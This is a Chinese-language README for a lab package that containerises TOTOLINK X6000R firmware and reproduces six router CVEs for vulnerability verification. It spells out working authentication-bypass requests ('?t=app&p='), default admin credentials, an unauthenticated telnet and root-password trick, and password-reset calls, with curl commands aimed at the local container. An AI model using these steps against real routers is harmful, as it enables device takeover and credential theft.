# TOTOLINK X6000R 9.4.0cu.1640_B20260528 —— 固件镜像与 6 条 PASS CVE 复现交付

本目录交付：TOTOLINK X6000R 官方固件 9.4.0cu.1640_B20260528 的可启动 Docker 镜像（vendor
rootfs 原样 + 启动/健康检查脚本），以及在该固件上实测复现为 PASS 的 6 条 CVE —— 每条都有
PoC、真实抓包、报告与 nonce 绑定证据。

结论速览：**6 条：PASS=6**（NVD 关键词检索 `TOTOLINK X6000R` 共 64 条曾在 1640 上逐条实测，
仅这 6 条 PASS；其余 58 条未通过 / 未验证，已从本交付移除，不在本目录内）。

## 0. PASS（6 条，均有真实抓包 + nonce 绑定）

| CVE | 一句话证据 | 帧数 |
|---|---|---|
| CVE-2026-155294 | `?t=app&p=` 跳过 token 校验调用 `getLanCfg`，返回 lanIp 192.168.1.1；无查询串 / 错 p 均 token invalid | 84 |
| CVE-2026-155293 | 无 token 的 `getSysStatusCfg` 直接返回系统状态（model=X6000R, fmVersion=V9.4.0cu.1640, lanMac） | 42 |
| CVE-2026-155295 | 无 token 的 `getVpnAccountCfg` / `setVpnAccountCfg` / `delVpnAccountCfg` 可读/写/删 `/etc/config/ppp_user` 并回读明文口令 | 98 |
| CVE-2026-155296 | 出厂 admin/admin（md5 21232f29…）可直接 `loginAuth` 成功，且可经 `setAppBind` 绑定 `?t=app` 通道 | 140 |
| CVE-2026-140263 | 无 token 的 `?action=telnet` 直达 `sub_4151C0`，用 base64(commitid) 与设备日期即可改 root 口令并起 telnetd | 122 |
| CVE-2023-46978 | 经 `?t=app&p=` 绕过调 `setWizardCfg`，可重置登录密码与 2.4G/5G WiFi 密码并用新密码登录成功 | 70 |

逐条证据的完整英文原文见文末「复现状态（自动生成）」表。

## 1. 交付物

| 路径 | 内容 |
|---|---|
| `MANIFEST.json` | 交付契约（image digest、6 条 PASS 的 verdict / evidence / title / verified_at / nonce / pcap sha256 / 帧数） |
| `REPORT-CVE-*.md` | 6 份逐条复现报告（根因、复现环境、前置条件、步骤、证据、边界） |
| `poc/cve-*.py` | 6 个可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`，把 `REPRO_NONCE` 带进请求（`X-Repro-Nonce` 头） |
| `evidence/CVE-*.pcap` | 6 个 PASS 条目的真实抓包（84 / 42 / 98 / 140 / 122 / 70 帧） |
| `evidence/SHA256SUMS` | PCAP 校验和 |
| `evidence/MAP.tsv` | 抓包溯源（接口 / 过滤器 / 起止时间 / 帧数 / sha256 / nonce） |
| `docs/` | 空（NVD 候选由用户手工给出，不跑扩展检索） |

固件来源（构建材料已归档到构建目录，不在交付目录内）：
`TOTOLINK_C8380R_X6000R_IP04499_MT7981_SPI_16M256M_V9.4.0cu.1640_B20260528_ALL.web`
sha256 `19b7a6acece72aea5d28757fd5d267433c7c032d74cde048065cd28f753422dc`
（TOTOLINK 台湾官网 X6000R 支持页 → Google Drive 下载；FIT 镜像偏移 0x2E0000 处为 squashfs）。

## 2. 镜像

| 字段 | 值 |
|---|---|
| 镜像 digest | `sha256:7e7ef580678e2cf505e869c8921417f74d3ee218ad5fbf4ed8e41c2c1fec780c` |
| 应用名:标签 | `totolink-x6000r:9.4.0cu.1640_B20260528`（命名空间前缀按脱敏规则不在交付文档中写出，用下方命令自发现） |
| 镜像体积 | 14,606,617 字节（约 13.93 MiB） |
| 导出 tar | 位于交付时指定的目录，sha256 `8fe20d8f8b46f4280447f4214b979dd50435296f84e749348b6e1e92141318c8`（`docker load` 回环校验 ID 一致） |

镜像内容：厂商固件 squashfs 的 rootfs 原样（`/usr/sbin/shttpd`、`/usr/bin/cs_init`、
`/etc/config/*`、`/web` 等均为厂商 AArch64 musl 二进制/配置，未改动），
外加 `/entry.sh`（跑 `cs_init` 后 `exec /usr/sbin/shttpd -root /web -ports 80`）与
`/healthcheck.sh`（`GET /` 首行匹配 `HTTP/<ver> 2xx|3xx`）。`FROM scratch`，`EXPOSE 80/tcp`，
带 `HEALTHCHECK`。宿主是 arm64，容器直接原生执行 AArch64 二进制（不需要 qemu）。

## 3. 导入与启动

```bash
docker load -i <导出 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':9\.4\.0cu\.1640_B20260528$' | head -1)
docker run -itdP --name x6000lab "$IMG"      # -P：每次分配不同的宿主端口
docker port x6000lab 80/tcp                  # 形如 0.0.0.0:56158 -> 取冒号后的端口
```

- 就绪时间约数秒（`docker ps` 显示 `(healthy)`）。
- 设备默认配置 `system.crpc.app_bind` 未设置（`uci get system.crpc.app_bind` → Entry not found）。

## 4. 一键验证

```bash
PORT=$(docker port x6000lab 80/tcp | sed 's/.*://')
# 1) 对照：无 token 调 getLanCfg -> errcode -1 "token invalid"
curl --noproxy '*' -s -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi" \
     -H 'Content-Type: application/json' -d '{"topicurl":"getLanCfg"}'
# 2) 触发：?t=app&p= 绕过鉴权 -> 返回 LAN 配置（lanIp 192.168.1.1）
curl --noproxy '*' -s -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi?t=app&p=" \
     -H 'Content-Type: application/json' -d '{"topicurl":"getLanCfg"}'
# 3) 或直接跑任意一条 PASS 的 PoC
REPRO_NONCE=RV-local-1234567890 python3 poc/cve-2026-155294.py --target "http://127.0.0.1:$PORT"
```

单条复现（含抓包 + 校验 nonce 绑定）：

```bash
bash <插件根>/kit/scripts/repro-verify.sh poc/cve-2026-155294.py \
     --target "http://127.0.0.1:$PORT" --cve CVE-2026-155294 --iface lo0 \
     --capture-port "$PORT" --json
```

## 5. 复现说明

- 机制：shttpd 对 `/cgi-bin/cstecgi.cgi` 的请求按查询串 `t` 分发；`t=app` 时把 `p`（缺省
  为空）与 UCI `system.crpc.app_bind` 比较，相等则直接进入 topic handler，跳过 token 校验。
  设备默认该选项未配置（空串），因此 `?t=app&p=`（或省略 `p`）即可在无 token 的情况下调用
  `getLanCfg` 等 topic。普通路径要求 query `token` 等于 `/var/cste/temp_status` 里的
  `session_id`（shttpd 启动时写入）。
- 鉴权事实：topic 表 140 项，部分 topic 的 `auth_flag=0`（如 `getSysStatusCfg`、
  `getVpnAccountCfg`、`setVpnAccountCfg`、`delVpnAccountCfg`、`setLanguageCfg`、`setAppBind`）
  完全不需要 token；其余 topic（`auth_flag=1`）在 1640 上借助 `?t=app&p=` 绕过触达。
  每条 PASS 报告 §2 都写明了它用哪条路径触达 handler。
- 对照：不带查询串、`t=app&p=wrong`、`t=other&p=`、`p=` 均回 `{"errcode":-1,"errmsg":"token invalid"}`。

## 6. 边界

- 本交付只含 6 条 PASS。NVD 关键词检索 `TOTOLINK X6000R` 共 64 条曾在 1640 上逐条实测，
  其余 58 条（FAIL / UNVERIFIED）未通过或未验证，已从本交付移除（PoC / 报告 / MANIFEST 条目
  归档在交付目录外的 `_build/agents/deep1/removed_nonpass/`）。
- 所有实测在 `9.4.0cu.1640_B20260528` 镜像内进行（AArch64 原生，无 qemu）。公告针对旧版本
  （652 / 852 / 1041 / 1360 / 1498）的结论在 1640 上可能已修复。
- 未测 WAN 侧、物理设备、未做 140 topic 穷举扫描。
- 每条报告末尾的 §7 / §8 写有该条的逐项边界与参考链接。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-155294 | PASS | 84 | evidence/CVE-2026-155294.pcap | poc/cve-2026-155294.py | REPORT-CVE-2026-155294.md | POST /cgi-bin/cstecgi.cgi?t=app&p= topicurl=getLanCfg returned 200 lanIp=192.168.1.1 without any token; controls no-query / t=app&p=wrong / t=other&p= / p= all returned errcode -1 token invalid |
| CVE-2026-155293 | PASS | 42 | evidence/CVE-2026-155293.pcap | poc/cve-2026-155293.py | REPORT-CVE-2026-155293.md | unauthenticated POST /cgi-bin/cstecgi.cgi {"topicurl":"getSysStatusCfg"} returned 200 model=X6000R fmVersion=V9.4.0cu.1640 lanMac=1C:F4:08:53:15:6C with no token; control getLanCfg without token still returned errcode -1 token invalid |
| CVE-2026-155295 | PASS | 98 | evidence/CVE-2026-155295.pcap | poc/cve-2026-155295.py | REPORT-CVE-2026-155295.md | unauthenticated POST /cgi-bin/cstecgi.cgi with topicurl getVpnAccountCfg/setVpnAccountCfg/delVpnAccountCfg all succeeded with no token: get returned the rule list, set created account bdvpnacct (re-read showed plaintext pass), del removed it; controls getLanCfg and setVpnPassCfg without token returned errcode -1 token invalid |
| CVE-2026-155296 | PASS | 140 | evidence/CVE-2026-155296.pcap | poc/cve-2026-155296.py | REPORT-CVE-2026-155296.md | hard-coded factory admin credential (admin/admin, md5 21232f297a57a5a743894a0e4a801fc3, /etc/config/system) is accepted twice on 1640 without any token: (1) unauthenticated setAppBind with bind_password=md5("admin") returns error=success and writes crpc.app_bind, after which ?t=app&p=<app_bind> getLanCfg returns lanIp=192.168.1.1; (2) loginAuth with md5(admin)/md5(admin) returns loginFlag 0 "Login Succeeded" + token; controls: wrong bind_password -> error=fail, ?t=app&p=wrongvalue -> token invalid, wrong login password -> Login Failed |
| CVE-2026-140263 | PASS | 122 | evidence/CVE-2026-140263.pcap | poc/cve-2026-140263.py | REPORT-CVE-2026-140263.md | unauthenticated POST /cgi-bin/cstecgi.cgi?action=telnet went to sub_4151C0 without any token: enable=2 and enable=1 with password=MzJmMjYzZjJjOA (base64 of sysinfo.commitid 32f263f2c8) and code=12182026 (device date, from the HTTP Date header) both returned errcode 0 OK; controls: wrong password -3, wrong code -4, action=telnetX -1, enable=3 -2, non-numeric enable -9 Parameter Error, getLanCfg without token -> token invalid |
| CVE-2023-46978 | PASS | 70 | evidence/CVE-2023-46978.pcap | poc/cve-2023-46978.py | REPORT-CVE-2023-46978.md | ?t=app&p= bypass setWizardCfg returned success on 1640, getSysStatusCfg readback showed key ''->'bBwifi2026' / key5g ''->'bBwifi5g2026', and loginAuth with md5(new password) returned Login Succeeded; the same request without the bypass is token invalid |

总计 6 条：PASS=6 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
